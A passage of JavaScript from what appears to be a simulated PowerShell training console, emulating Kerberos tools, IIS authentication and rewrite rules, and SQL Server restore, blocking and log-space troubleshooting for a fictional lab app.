    return ['Usage: setspn [modifiers switch] [accountname]', '  -L  list SPNs registered to an account', '  -Q  query for the existence of an SPN', '  -S  add an SPN after checking for duplicates', '  -D  delete an SPN', '  -X  search for duplicate SPNs'];
  }, { app: true });
  def('klist', 'Lists or deletes your cached Kerberos tickets (an older program, not a cmdlet).', function (b) {
    var a = appArgs(this, b).join(' ').toLowerCase();
    if (/purge/.test(a)) { this._klistPurged = true; return ['', 'Current LogonId is 0:0x5a3f1', '        Deleting all tickets:', '        Ticket(s) purged!']; }
    var t = function (n, srv) { return ['#' + n + '>     Client: Test @ LAB.LOCAL', '        Server: ' + srv + ' @ LAB.LOCAL', '        KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96', '        Ticket Flags 0x40a10000 -> forwardable renewable pre_authent name_canonicalize', ''] };
    return ['', 'Current LogonId is 0:0x5a3f1', '', 'Cached Tickets: (2)', ''].concat(t(0, 'krbtgt/LAB.LOCAL'), t(1, 'HTTP/lab-web01.lab.local'));
  }, { app: true });

  // ---- what LabApp answers: authentication, rewrite rules and headers ----
  function i3RewriteRules(session, h) {
    var d = i3Load(session, i3Root(h) + '\\inetpub\\LabApp\\web.config');
    var el = d && i3ScopeEl(d, '', i3Steps('system.webServer/rewrite/rules'), false, 'web');
    if (!el) return [];
    return el.__kids.filter(function (k) { return k.__name === 'rule'; }).map(function (r) {
      var m = i3Kid(r, { name: 'match' }), a = i3Kid(r, { name: 'action' });
      return { name: i3Attr(r, 'name'), stop: /^true$/i.test(i3Attr(r, 'stopProcessing') || ''), url: m ? i3Attr(m, 'url') : null, ignoreCase: !m || !/^false$/i.test(i3Attr(m, 'ignoreCase') || ''),
        type: a ? (i3Attr(a, 'type') || 'None') : 'None', target: a ? i3Attr(a, 'url') : null, redirectType: a ? (i3Attr(a, 'redirectType') || 'Permanent') : 'Permanent' };
    });
  }
  var _iwrI3 = COMMANDS['invoke-webrequest'].impl;
  COMMANDS['invoke-webrequest'].impl = function (b, input, ctx) {
    var uri = toStr(b.get('Uri', 0)), m = /^(https?):\/\/(lab-web0[12])(\.lab\.local)?(:(\d+))?(\/[^?#]*)?(\?[^#]*)?/i.exec(uri), self = this;
    if (!m || (m[5] || (m[1] === 'https' ? '443' : '80')) === '80') return _iwrI3.call(this, b, input, ctx);
    var h = m[2].toUpperCase(), port = m[5] || (m[1].toLowerCase() === 'https' ? '443' : '80'), path = m[6] || '/', query = m[7] || '', hops = 0, maxRedir = b.has('MaximumRedirection') ? Number(b.get('MaximumRedirection')) : 5;
    var cmd = 'Invoke-WebRequest';
    // Authentication on the LabApp site.
    var anon = i3Bool(i3Effective(this, h, 'LabApp', 'system.webServer/security/authentication/anonymousAuthentication', 'enabled').value) === 'True';
    if (!anon) {
      var win = i3Bool(i3Effective(this, h, 'LabApp', 'system.webServer/security/authentication/windowsAuthentication', 'enabled').value) === 'True';
      var creds = b.sw('UseDefaultCredentials') || b.has('Credential');
      if (!win || !creds) throw new PSError(cmd + ' : The remote server returned an error: (401) Unauthorized.' + (win ? '' : ' (Anonymous is off and no other authentication is on: nobody can get in.)'));
      var name = m[2].toLowerCase() + (m[3] ? '.lab.local' : ''), wrong = this.spns().filter(function (a) { return a.name.toLowerCase() !== h.toLowerCase() && a.spns.some(function (s) { return s.toLowerCase() === 'http/' + name; }); })[0];
      if (wrong && !b.has('Credential')) {
        this.addEvent(COMPUTER, 'System', 'Error', 'Microsoft-Windows-Security-Kerberos', 4, 'The Kerberos client received a KRB_AP_ERR_MODIFIED error from the server ' + h.toLowerCase() + '$. The target name used was HTTP/' + name + '. This indicates that the target server failed to decrypt the ticket provided by the client. This can occur when the target server principal name (SPN) is registered on an account other than the account the target service is using. Ensure that the target SPN is only registered on the account used by the server.');
        throw new PSError(cmd + ' : The remote server returned an error: (401) Unauthorized.');
      }
    }
    // URL Rewrite rules in the site's web.config.
    var rules = i3RewriteRules(this, h);
    for (var guard = 0; guard < 10; guard++) {
      var rel = path.replace(/^\//, ''), redirect = null;
      for (var i = 0; i < rules.length; i++) {
        var r = rules[i]; if (!r.url) continue;
        var re; try { re = new RegExp(r.url, r.ignoreCase ? 'i' : ''); } catch (e) { throw new PSError(cmd + ' : The remote server returned an error: (500) Internal Server Error. (The rule "' + r.name + '" has a pattern that isn\'t a valid regular expression.)'); }
        var mm = re.exec(rel); if (!mm) continue;
        var target = (r.target || '').replace(/\{R:(\d)\}/g, function (_, n) { return mm[Number(n)] || ''; });
        if (r.type === 'Redirect') { redirect = { status: { Permanent: 301, Found: 302, SeeOther: 303, Temporary: 307 }[r.redirectType] || 301, to: target }; break; }
        if (r.type === 'Rewrite') { rel = target.replace(/^\//, ''); path = '/' + rel; }
        if (r.type === 'AbortRequest') throw new PSError(cmd + ' : The underlying connection was closed: An unexpected error occurred on a receive.');
        if (r.stop) break;
      }
      if (!redirect) break;
      var loc = /^https?:\/\//i.test(redirect.to) ? redirect.to : m[1] + '://' + m[2] + (m[3] || '') + ':' + port + '/' + redirect.to.replace(/^\//, '');
      if (hops >= maxRedir) {
        var hh = newHash(); [['Location', loc], ['Server', 'Microsoft-IIS/10.0']].forEach(function (x) { hh.__data[x[0].toLowerCase()] = x[1]; hh.__keys[x[0].toLowerCase()] = x[0]; });
        this.nonTerm(cmd + ' : The maximum redirection count has been exceeded. To increase the number of redirections allowed, supply a higher value to the -MaximumRedirection parameter.', ctxFor(b));
        return { __type: 'WebResponse', StatusCode: redirect.status, StatusDescription: redirect.status === 301 ? 'Moved Permanently' : redirect.status === 302 ? 'Found' : 'Redirect', Content: '', Headers: hh, RawContentLength: 0 };
      }
      hops++;
      var nm2 = /^(https?):\/\/[^\/]+(\/[^?#]*)?/i.exec(loc); path = nm2 && nm2[2] ? nm2[2] : '/';
    }
    var finalUri = m[1] + '://' + m[2] + (m[3] || '') + ':' + port + path + query, b2 = Object.create(b);
    b2.get = function (n, p) { return /^uri$/i.test(n) ? finalUri : b.get(n, p); };
    var r0 = _iwrI3.call(this, b2, input, ctx);
    if (r0 && r0.__type === 'WebResponse') {
      // Static files: show the file's own content.
      if (/\.[a-z0-9]+$/i.test(path) && port === '8080') {
        var f = this.fs[(i3Root(h) + '\\inetpub\\LabApp' + decodeURIComponent(path).replace(/\//g, '\\')).toLowerCase()];
        if (f && f.content) { r0.Content = f.content; r0.RawContentLength = f.content.length; }
      }
      var headers = r0.Headers, set = function (k, v) { headers.__data[k.toLowerCase()] = v; headers.__keys[k.toLowerCase()] = k; };
      if (port === '8080') {
        i3Collection(this, h, 'LabApp', 'system.webServer/httpProtocol/customHeaders').forEach(function (c) { set(i3Attr(c, 'name'), i3Attr(c, 'value')); });
        if (i3Bool(i3Effective(this, h, 'LabApp', 'system.webServer/security/requestFiltering', 'removeServerHeader').value) === 'True') { delete headers.__data.server; delete headers.__keys.server; }
      }
      if (hops) r0.BaseResponse = { __type: 'PSCustomObject', ResponseUri: finalUri };
    }
    return r0;
  };

  // ---- files: LabApp 2.5, a help folder for rewrite rules, and busier logs ----
  function i3Rand(seed) { var x = seed; return function () { x = (x * 1103515245 + 12345) % 2147483648; return x / 2147483648; }; }
  function i3BusyLog(day, ip, seed) {
    var rnd = i3Rand(seed), pages = ['/', '/', '/', '/help/index.html', '/reports/', '/reports/summary.html', '/reports/export.html', '/site.css', '/api/orders', '/api/orders'], clients = ['10.10.30.15', '10.10.30.44', '10.10.30.71', '10.10.30.88', '10.10.30.88', '10.10.30.88', '10.10.30.102'];
    var lines = [];
    for (var i = 0; i < 90; i++) {
      var mins = 8 * 60 + Math.floor(i * 9.5 + rnd() * 6), page = pages[Math.floor(rnd() * pages.length)], c = clients[Math.floor(rnd() * clients.length)];
      var tt = page === '/reports/export.html' ? 3800 + Math.floor(rnd() * 5200) : page === '/api/orders' ? 120 + Math.floor(rnd() * 380) : 4 + Math.floor(rnd() * 60);
      var st = (i % 23 === 7) ? 500 : (page === '/site.css' && i % 5 === 0) ? 304 : 200;
      var t = ('0' + Math.floor(mins / 60)).slice(-2) + ':' + ('0' + (mins % 60)).slice(-2) + ':' + ('0' + Math.floor(rnd() * 60)).slice(-2);
      lines.push([t, 'GET', page, 8080, c, st, 0, 0, tt]);
    }
    return iisLog(day, ip, lines);
  }
  var _makeFsI3 = makeFs;
  makeFs = function () {
    var fs = _makeFsI3();
    function dir(p, age) { if (!fs[p.toLowerCase()]) fs[p.toLowerCase()] = { type: 'dir', path: p, mtime: daysAgo(age || 10, 9), ctime: daysAgo(300, 9) }; }
    function file(p, content, age, size) { var d = daysAgo(age === undefined ? 1 : age, 11); fs[p.toLowerCase()] = { type: 'file', path: p, content: content || '', mtime: d, ctime: d, size: size }; }
    var help = '<!DOCTYPE html><html><head><title>LabApp help</title></head><body><h1>LabApp help</h1><p><a href="tls.html">TLS settings</a></p></body></html>\r\n';
    var tls = '<!DOCTYPE html><html><head><title>TLS help</title></head><body><h1>TLS help</h1><p>LabApp accepts TLS 1.2 only.</p></body></html>\r\n';
    [['C:', 'LAB-WEB01', '10.10.20.21', 41], ['\\\\LAB-WEB02\\C$', 'LAB-WEB02', '10.10.20.22', 97]].forEach(function (x) {
      var root = x[0];
      dir(root + '\\inetpub\\LabApp\\help', 30);
      file(root + '\\inetpub\\LabApp\\help\\index.html', help, 30); file(root + '\\inetpub\\LabApp\\help\\tls.html', tls, 30);
      file(root + '\\inetpub\\LabApp\\reports\\summary.html', '<!DOCTYPE html><html><head><title>Summary</title></head><body><h1>Summary report</h1></body></html>\r\n', 20);
      dir(root + '\\inetpub\\logs', 30); dir(root + '\\inetpub\\logs\\LogFiles', 30); dir(root + '\\inetpub\\logs\\LogFiles\\W3SVC2', 30);
      file(root + '\\inetpub\\logs\\LogFiles\\W3SVC2\\u_ex' + ymd(daysAgo(2)) + '.log', i3BusyLog(daysAgo(2), x[2], x[3]), 2);
    });
    // An old file left on LAB-WEB02 by an earlier, hand-copied deploy.
    file('\\\\LAB-WEB02\\C$\\inetpub\\LabApp\\bin\\LabApp.Legacy.dll', 'MZ LabApp.Legacy 1.9', 200, 412672);
    dir('\\\\LAB-WEB02\\C$\\inetpub\\LabApp\\bin', 60); dir('C:\\inetpub\\LabApp\\bin', 60);
    var pkg = [['bin\\LabApp.dll', 'MZ LabApp 2.5.0 build 3170', 2215936], ['bin\\LabApp.Data.dll', 'MZ LabApp.Data 2.5.0', 917504], ['bin\\Newtonsoft.Json.dll', 'MZ Json 13.0.3', 711952],
      ['web.config', WEBCONFIG, 1120], ['index.html', '<!DOCTYPE html><html><head><title>LabApp</title></head><body><h1>LabApp 2.5</h1></body></html>\r\n', 2350], ['site.css', 'body{font-family:sans-serif;margin:2rem}', 18530],
      ['help\\index.html', help, 400], ['help\\tls.html', tls, 380], ['reports\\index.html', '<!DOCTYPE html><html><head><title>Reports</title></head><body><h1>Reports</h1></body></html>\r\n', 300], ['reports\\summary.html', '<!DOCTYPE html><html><head><title>Summary</title></head><body><h1>Summary report</h1></body></html>\r\n', 310], ['reports\\web.config', REPORTS_GOOD, 420], ['Release-notes.txt', 'LabApp 2.5: export page streams large reports, new help pages. Per-server settings stay in appsettings.json, which the package does not include.', 960]];
    ['C:\\Lab\\Deploy\\LabApp-2.5', 'C:\\Lab\\Deploy\\LabApp-2.5\\bin', 'C:\\Lab\\Deploy\\LabApp-2.5\\help', 'C:\\Lab\\Deploy\\LabApp-2.5\\reports'].forEach(function (d) { dir(d, 1); });
    pkg.forEach(function (f) { file('C:\\Lab\\Deploy\\LabApp-2.5\\' + f[0], f[1], 1, f[2]); });
    return fs;
  };


  // The call operator with a script block: & $sb, & $hash.Key, & ($x).
  var _runCommandI3 = Session.prototype.runCommand;
  Session.prototype.runCommand = function (el, input, isFirst) {
    if (el && el.callee) {
      var v = this.evalExpr(el.callee);
      if (v && v.__type === 'ScriptBlock') {
        var body = v.body || [], params = [], lead = 0, attrs = [];
        while (lead < body.length && body[lead].t === 'cmdletbinding') { attrs = attrs.concat(body[lead].attrs); lead++; }
        if (body[lead] && body[lead].t === 'param') { params = body[lead].params; lead++; }
        return this.invokeFunction({ t: 'funcdef', name: 'ScriptBlock', attrs: attrs, params: params, body: body.slice(lead), blocks: null }, { name: 'ScriptBlock', args: el.args }, input);
      }
      if (v && v.__type === 'CommandInfo') v = v.Name;
      var copy = {}; for (var k in el) copy[k] = el[k]; delete copy.callee; copy.name = toStr(v);
      return _runCommandI3.call(this, copy, input, isFirst);
    }
    return _runCommandI3.call(this, el, input, isFirst);
  };


  // =====================================================================
  //  SQL Server troubleshooting, Days 6 to 10: a LabApp restore chain,
  //  a transaction log held open by a forgotten session, Agent jobs,
  //  blocking, and index maintenance.
  // =====================================================================
  function s3Q(d) { var x = new Date(d.getTime()); x.setSeconds(0, 0); return x; }
  Session.prototype.sql3 = function () {
    if (this._sql3) return this._sql3;
    var now = Date.now(), full = new Date(now - 21 * 3600000); full.setMinutes(30, 0, 0);
    var logs = [], t = new Date(full.getTime() + 15 * 60000), lsn = 412000;
    var fmt = function (d) { return d.getFullYear() + ('0' + (d.getMonth() + 1)).slice(-2) + ('0' + d.getDate()).slice(-2) + '_' + ('0' + d.getHours()).slice(-2) + ('0' + d.getMinutes()).slice(-2); };
    var prev = full;
    while (t.getTime() < now - 60000) { logs.push({ start: prev, end: new Date(t.getTime()), file: 'D:\\Backup\\LabApp\\LabApp_LOG_' + fmt(t) + '.trn', first: lsn, last: lsn + 180 }); lsn += 180; prev = new Date(t.getTime()); t = new Date(t.getTime() + 15 * 60000); }
    var mistake = s3Q(new Date(now - 3 * 3600000 - 7 * 60000));
    var opened = new Date(now - 3 * 86400000); opened.setHours(16, 48, 12, 0);
    this._sql3 = {
      full: { start: new Date(full.getTime() - 4 * 60000), end: full, file: 'D:\\Backup\\LabApp\\LabApp_FULL_' + fmt(full) + '.bak', first: 411900, last: 412000 },
      logs: logs, mistake: mistake, restores: {}, blocker: true, opened: opened, logBackedUpAfterKill: false,
      jobStepDb: 'LabReports_Stage', jobOwner: 'LAB\\jdoe', jobNotify: null, operators: [], maintEnabled: false, maintRan: null, loadRan: null,
      history: []
    };
    return this._sql3;
  };
  function s3Data(st, name) {
    if (/^labapp$/i.test(name)) return { asOf: new Date() };
    return st.restores[name.toLowerCase()] || null;
  }
  function s3Orders(asOf, st, status) {
    var before = asOf.getTime() < st.mistake.getTime();
    if (status === 'open') return before ? 312 : 0;
    return before ? 1250 : 938;
  }
  function s3Dt(s) { var d = new Date(String(s).replace(' ', 'T')); if (isNaN(d.getTime())) throw new PSError("Invoke-Sqlcmd : Conversion failed when converting date and/or time from character string. ('" + s + "' isn't a date like '2026-12-20T10:30:00'.)"); return d; }
  var S3_SESSIONS = function (st) {
    var lb = function (m) { return new Date(Date.now() - m * 60000); };
    var list = [
      [1, 'BACKGROUND', 'sa', '', '  .', 'master', 'LOG WRITER', '', 0],
      [52, 'RUNNABLE', 'LAB\\Test', 'LAB-WEB01', '  .', 'master', 'SELECT INTO', 'SQLCMD', 0],
      [58, 'sleeping', 'LAB\\svc-sqlagent', 'LAB-SQL01', '  .', 'msdb', 'AWAITING COMMAND', 'SQLAgent - Generic Refresher', 2]
    ];
    if (st.blocker) list.push([64, 'sleeping', 'LAB\\jsmith-adm', 'LAB-ADM01', '  .', 'LabApp', 'AWAITING COMMAND', 'Microsoft SQL Server Management Studio - Query', Math.round((Date.now() - st.opened.getTime()) / 60000)],
      [71, 'SUSPENDED', 'LAB\\LAB-WEB01$', 'LAB-WEB01', '64', 'LabApp', 'UPDATE', 'LabApp', 4], [73, 'SUSPENDED', 'LAB\\LAB-WEB02$', 'LAB-WEB02', '71', 'LabApp', 'SELECT', 'LabApp', 3],
      [75, 'SUSPENDED', 'LAB\\svc-report', 'LAB-SQL01', '64', 'LabApp', 'SELECT', 'LabReports loader', 6]);
    else list.push([71, 'sleeping', 'LAB\\LAB-WEB01$', 'LAB-WEB01', '  .', 'LabApp', 'AWAITING COMMAND', 'LabApp', 0]);
    return list.map(function (x) { return { spid: x[0], status: x[1], login: x[2], host: x[3], blk: x[4], db: x[5], cmd: x[6], prog: x[7], last: lb(x[8]) }; });
  };
  var _sqlcmdS3 = COMMANDS['invoke-sqlcmd'].impl;
  COMMANDS['invoke-sqlcmd'].impl = function (b, input, ctx) {
    var qtext = b.has('Query') ? toStr(b.get('Query', 0)) : (b.pos.length ? toStr(b.get('', 0)) : '');
    var q = qtext.replace(/\s+/g, ' ').trim(), ql = q.toLowerCase(), self = this, st = this.sql3(), verbose = b.sw('Verbose');
    var mine = /backupmediafamily|^restore (headeronly|filelistonly|log)\b|^restore database \[?\w+\]? with recovery|labapp_(full|log)_|labapp_restore|dbcc sqlperf|log_reuse_wait|dbcc opentran|dm_exec_sessions|dm_exec_requests|sp_who2?\b|dbcc inputbuffer|dm_exec_input_buffer|^kill \d+|^backup log|database_files|sysjobs|sysjobsteps|sysjobhistory|sp_update_job|sp_start_job|sp_add_operator|sysoperators|dm_db_index_physical_stats|sys\.stats|stats_date|^alter index|^update statistics|count\(\*\).*orders|from dbo\.orders/.test(ql);
    if (!mine) return _sqlcmdS3.call(this, b, input, ctx);
    // Same connection rules as every other query: a quick SELECT 1 through the normal path.
    var bc = Object.create(b); bc.get = function (n, p) { return /^query$/i.test(n) ? 'SELECT 1' : b.get(n, p); }; bc.has = function (n) { return /^query$/i.test(n) ? true : b.has(n); };
    _sqlcmdS3.call(this, bc, input, ctx);
    var db = toStr(b.get('Database') || 'master'), dbs = this.sqlDbs();
    var say = function (t) { if (verbose) self.emitText('VERBOSE: ' + t, 'warn'); };
    var dbRow = function (n) { return dbs.filter(function (d) { return d[0].toLowerCase() === n.toLowerCase(); })[0]; };
    var asCol = function (def) { var m = /\bas\s+\[?(\w+)\]?/i.exec(q); return m ? m[1] : def; };
    var limit = function (rows) { var m = /\btop\s*\(?\s*(\d+)/i.exec(q); return m ? rows.slice(0, Number(m[1])) : rows; };
    // ---- backup history with file names ----
    if (/backupmediafamily/.test(ql)) {
      var rows = [st.full].map(function (f) { return { t: 'D', f: f }; }).concat(st.logs.map(function (f) { return { t: 'L', f: f }; }));
      if (/type\s*=\s*'d'/.test(ql)) rows = rows.filter(function (r) { return r.t === 'D'; });
      if (/type\s*=\s*'l'/.test(ql)) rows = rows.filter(function (r) { return r.t === 'L'; });
      var after = /backup_(?:start|finish)_date\s*>=?\s*'([^']+)'/i.exec(q); if (after) { var ad = s3Dt(after[1]); rows = rows.filter(function (r) { return r.f.end.getTime() > ad.getTime(); }); }
      if (/database_name\s*=\s*n?'(\w+)'/i.exec(q) && !/labapp/i.test(/database_name\s*=\s*n?'(\w+)'/i.exec(q)[1])) rows = [];
      if (/\bdesc\b/.test(ql)) rows.reverse();
      return limit(rows.map(function (r) { return row({ type: r.t, backup_start_date: r.f.start, backup_finish_date: r.f.end, first_lsn: r.f.first + '0000000100001', last_lsn: r.f.last + '0000000100001', physical_device_name: r.f.file }); }));
    }
    var findBackup = function (file) {
      var f = [st.full].concat(st.logs).filter(function (x) { return x.file.toLowerCase() === file.toLowerCase(); })[0];
      if (!f) throw new PSError("Invoke-Sqlcmd : Cannot open backup device '" + file + "'. Operating system error 2(The system cannot find the file specified.). RESTORE is terminating abnormally.");
      return f;
    };
    var hm = /^restore (headeronly|filelistonly) from disk\s*=\s*n?'([^']+)'/i.exec(q);
    if (hm) {
      var bf = findBackup(hm[2]), isFull = bf === st.full;
      if (hm[1].toLowerCase() === 'filelistonly') return [row({ LogicalName: 'LabApp', PhysicalName: 'D:\\SQLData\\LabApp.mdf', Type: 'D', SizeMB: 1229 }), row({ LogicalName: 'LabApp_log', PhysicalName: 'D:\\SQLLogs\\LabApp_log.ldf', Type: 'L', SizeMB: 2048 })];
      return row({ BackupName: isFull ? 'LabApp-Full' : 'LabApp-Log', BackupType: isFull ? 1 : 2, DatabaseName: 'LabApp', FirstLSN: bf.first + '0000000100001', LastLSN: bf.last + '0000000100001', BackupStartDate: bf.start, BackupFinishDate: bf.end, RecoveryModel: 'FULL' });
    }
    // ---- RESTORE DATABASE from a LabApp full backup ----
    var rd = /^restore database \[?(\w+)\]? from disk\s*=\s*n?'([^']+)'(.*)$/i.exec(q);
    if (rd) {
      var target = rd[1], rest = rd[3] || '', bfull = findBackup(rd[2]);
      if (bfull !== st.full) throw new PSError('Invoke-Sqlcmd : The backup set holds a backup of a database other than the existing database. (That file is a log backup: restore the full backup first, with RESTORE DATABASE, then the logs with RESTORE LOG.)');
      if (dbRow(target) && !/\breplace\b/i.test(rest)) {
        if (/^labapp$/i.test(target)) throw new PSError('Invoke-Sqlcmd : The tail of the log for the database "LabApp" has not been backed up. Use BACKUP LOG WITH NORECOVERY to backup the log if it contains work you do not want to lose. Use the WITH REPLACE or WITH STOPAT clause of the RESTORE statement to just overwrite the contents of the log. RESTORE DATABASE is terminating abnormally. (Never restore over the live database to recover rows: restore a copy under a new name.)');
        throw new PSError('Invoke-Sqlcmd : The backup set holds a backup of a database other than the existing \'' + target + '\' database. RESTORE DATABASE is terminating abnormally. (Drop the old test copy first, or restore under a new name.)');
      }
      if (!/\bmove\b/i.test(rest)) throw new PSError("Invoke-Sqlcmd : The file 'D:\\SQLData\\LabApp.mdf' cannot be overwritten.  It is being used by database 'LabApp'. File 'LabApp' cannot be restored to 'D:\\SQLData\\LabApp.mdf'. Use WITH MOVE to identify a valid location for the file. RESTORE DATABASE is terminating abnormally.");
      if (/^labapp$/i.test(target)) throw new PSError('Invoke-Sqlcmd : The practice console won\'t restore over the live LabApp database. Restore a copy under a new name, like LabApp_Restore.');
      var norec = /\bnorecovery\b/i.test(rest);
      var ex = dbRow(target); if (ex) ex[1] = norec ? 'RESTORING' : 'ONLINE'; else dbs.push([target, norec ? 'RESTORING' : 'ONLINE', 'FULL']);
      st.restores[target.toLowerCase()] = { state: norec ? 'RESTORING' : 'ONLINE', idx: -1, asOf: st.full.end, stopped: false, stopAt: null };
      say("Processed 157402 pages for database '" + target + "', file 'LabApp' on file 1."); say("Processed 6 pages for database '" + target + "', file 'LabApp_log' on file 1.");
      say('RESTORE DATABASE successfully processed 157408 pages in 9.214 seconds (133.461 MB/sec).');
      if (norec) say("The database '" + target + "' is in the RESTORING state. Restore more log backups, then finish with RESTORE DATABASE [" + target + '] WITH RECOVERY.');
      return [];
    }
    var rl = /^restore log \[?(\w+)\]? from disk\s*=\s*n?'([^']+)'(.*)$/i.exec(q);
    if (rl) {
      var rs = st.restores[rl[1].toLowerCase()], lf = findBackup(rl[2]), li = st.logs.indexOf(lf), opts = rl[3] || '';
      if (lf === st.full) throw new PSError('Invoke-Sqlcmd : The media loaded on "' + rl[2] + '" is formatted to support 1 media families, but this is a full database backup, not a log backup. RESTORE LOG is terminating abnormally.');
      if (!rs || rs.state !== 'RESTORING') throw new PSError('Invoke-Sqlcmd : The log or differential backup cannot be restored because no files are ready to rollforward. RESTORE LOG is terminating abnormally. (Restore the full backup WITH NORECOVERY first, and keep NORECOVERY on every log until the last.)');
      if (rs.stopped) throw new PSError('Invoke-Sqlcmd : This log backup is after the point the database already stopped at (STOPAT). RESTORE LOG is terminating abnormally. (Finish with RESTORE DATABASE [' + rl[1] + '] WITH RECOVERY.)');
      if (li <= rs.idx) throw new PSError('Invoke-Sqlcmd : The log in this backup set terminates at LSN ' + lf.last + '0000000100001, which is too early to apply to the database. A more recent log backup that includes LSN ' + st.logs[rs.idx + 1 < st.logs.length ? rs.idx + 1 : rs.idx].first + '0000000100001 can be restored. RESTORE LOG is terminating abnormally.');
      if (li > rs.idx + 1) throw new PSError('Invoke-Sqlcmd : The log in this backup set begins at LSN ' + lf.first + '0000000100001, which is too recent to apply to the database. An earlier log backup that includes LSN ' + st.logs[rs.idx + 1].first + '0000000100001 can be restored. RESTORE LOG is terminating abnormally.');
      var sa = /\bstopat\s*=\s*n?'([^']+)'/i.exec(opts), stopAt = sa ? s3Dt(sa[1]) : null;
      if (stopAt && stopAt.getTime() < st.full.end.getTime()) throw new PSError('Invoke-Sqlcmd : The STOPAT clause specifies a point too early to allow this backup set to be restored. Choose a different stop point or use RESTORE DATABASE WITH RECOVERY to recover at the current point.');
      rs.idx = li;
      if (stopAt && stopAt.getTime() <= lf.end.getTime()) { rs.asOf = stopAt; rs.stopped = true; say('This log backup contains the STOPAT point: the database stopped at ' + fmtDate(stopAt, 'yyyy-MM-dd HH:mm:ss') + '.'); }
      else rs.asOf = lf.end;
      say("Processed 0 pages for database '" + rl[1] + "', file 'LabApp' on file 1."); say("Processed 41 pages for database '" + rl[1] + "', file 'LabApp_log' on file 1.");
      say('RESTORE LOG successfully processed 41 pages in 0.084 seconds (3.814 MB/sec).');
      if (!/\bnorecovery\b/i.test(opts)) { rs.state = 'ONLINE'; var dr0 = dbRow(rl[1]); if (dr0) dr0[1] = 'ONLINE'; }
      return [];
    }
    var rr = /^restore database \[?(\w+)\]? with recovery/i.exec(q);
    if (rr) {
      var rs2 = st.restores[rr[1].toLowerCase()];
      if (!rs2) return _sqlcmdS3.call(this, b, input, ctx);
      if (rs2.state !== 'RESTORING') throw new PSError("Invoke-Sqlcmd : The database '" + rr[1] + "' is already online. RESTORE DATABASE is terminating abnormally.");
      rs2.state = 'ONLINE'; dbRow(rr[1])[1] = 'ONLINE';
      say('RESTORE DATABASE successfully processed 0 pages in 0.412 seconds (0.000 MB/sec).');
      return [];
    }
    // ---- the Orders table ----
    if (/orders/.test(ql) && (/count\(\*\)/.test(ql) || /from dbo\.orders/.test(ql))) {
      var d0 = dbRow(db); if (d0 && d0[1] === 'RESTORING') throw new PSError("Invoke-Sqlcmd : Database '" + db + "' cannot be opened. It is in the middle of a restore.");
      var data = s3Data(st, db);
      if (!data) throw new PSError("Invoke-Sqlcmd : Invalid object name 'dbo.Orders'. (dbo.Orders is in LabApp, or a restored copy of it.)");
      var status = /status\s*=\s*n?'open'/i.test(q) ? 'open' : 'all';
      if (/count\(\*\)/.test(ql)) { var o = {}; o[asCol('Column1')] = s3Orders(data.asOf, st, status); return row(o); }
      var n0 = Math.min(5, s3Orders(data.asOf, st, status)), out = [];
      for (var i = 0; i < n0; i++) out.push(row({ OrderID: 48120 + i * 7, Customer: 'Lab Customer ' + (11 + i * 3), Status: status === 'open' ? 'Open' : (i % 3 ? 'Shipped' : 'Open'), Created: new Date(Date.now() - (5 - i) * 86400000) }));
      return limit(out);
    }
    // ---- log space, the open transaction, and sessions ----
    var logPct = function () { return st.blocker ? 99.2 : st.logBackedUpAfterKill ? 3.1 : 97.8; };
    if (/dbcc sqlperf/.test(ql)) return [['master', 1.99, 38.2], ['tempdb', 7.99, 9.6], ['model', 7.99, 18.4], ['msdb', 12.99, 22.7], ['LabApp', 2047.99, logPct()], ['LabReports', 99.99, 4.2]]
      .concat(dbs.filter(function (d) { return st.restores[d[0].toLowerCase()]; }).map(function (d) { return [d[0], 2047.99, 1.2]; }))
      .map(function (x) { return row({ 'Database Name': x[0], 'Log Size (MB)': x[1], 'Log Space Used (%)': x[2], Status: 0 }); });
    if (/log_reuse_wait/.test(ql)) return dbs.map(function (d) {
      var w = 'NOTHING'; if (/^labapp$/i.test(d[0])) w = st.blocker ? 'ACTIVE_TRANSACTION' : st.logBackedUpAfterKill ? 'NOTHING' : 'LOG_BACKUP';
      return row({ name: d[0], recovery_model_desc: d[2], log_reuse_wait_desc: w });
    });
    if (/dbcc opentran/.test(ql)) {
      var odb = (/opentran\s*\(\s*\[?'?(\w+)/i.exec(q) || [])[1] || db;
      if (!st.blocker || !/^labapp$/i.test(odb)) { say('No active open transactions.'); say('DBCC execution completed. If DBCC printed error messages, contact your system administrator.'); return /tableresults/.test(ql) ? [] : []; }
      if (/tableresults/.test(ql)) return [['OLDACT_SPID', '64'], ['OLDACT_UID', '1'], ['OLDACT_NAME', 'user_transaction'], ['OLDACT_LSN', '(412:2010:1)'], ['OLDACT_STARTTIME', fmtDate(st.opened, 'MMM d yyyy h:mm:sstt')]].map(function (x, i) { return row({ RecID: i, Field: x[0], Value: x[1] }); });
      ['Transaction information for database \'LabApp\'.', '', 'Oldest active transaction:', '    SPID (server process ID): 64', '    UID (user ID) : -1', '    Name          : user_transaction', '    LSN           : (412:2010:1)', '    Start time    : ' + fmtDate(st.opened, 'MMM d yyyy h:mm:ss:fff tt'), '    SID           : 0x0105000000000005150000004d3c', 'DBCC execution completed. If DBCC printed error messages, contact your system administrator.'].forEach(function (t) { self.emitText((verbose ? 'VERBOSE: ' : 'VERBOSE: ') + t, 'warn'); });
      if (!verbose) self.emitText('(DBCC OPENTRAN prints messages, not rows. Add -Verbose to see them in PowerShell, or use DBCC OPENTRAN WITH TABLERESULTS.)', 'note');
      return [];
    }
    if (/dm_exec_sessions/.test(ql)) {
      var ss = S3_SESSIONS(st).filter(function (x) { return x.spid > 50; });
      var sid = /session_id\s*=\s*(\d+)/i.exec(q); if (sid) ss = ss.filter(function (x) { return x.spid === Number(sid[1]); });
      return ss.map(function (x) { return row({ session_id: x.spid, login_name: x.login, host_name: x.host, program_name: x.prog, status: x.status === 'SUSPENDED' ? 'running' : x.status, open_transaction_count: x.spid === 64 ? 1 : (x.status === 'SUSPENDED' ? 1 : 0), last_request_end_time: x.last }); });
    }
    if (/dm_exec_requests/.test(ql)) {
      var rq = S3_SESSIONS(st).filter(function (x) { return x.status === 'SUSPENDED' || x.spid === 52; });
      if (/blocking_session_id\s*(<>|!=|>)\s*0/.test(ql)) rq = rq.filter(function (x) { return x.blk.trim() !== '.'; });
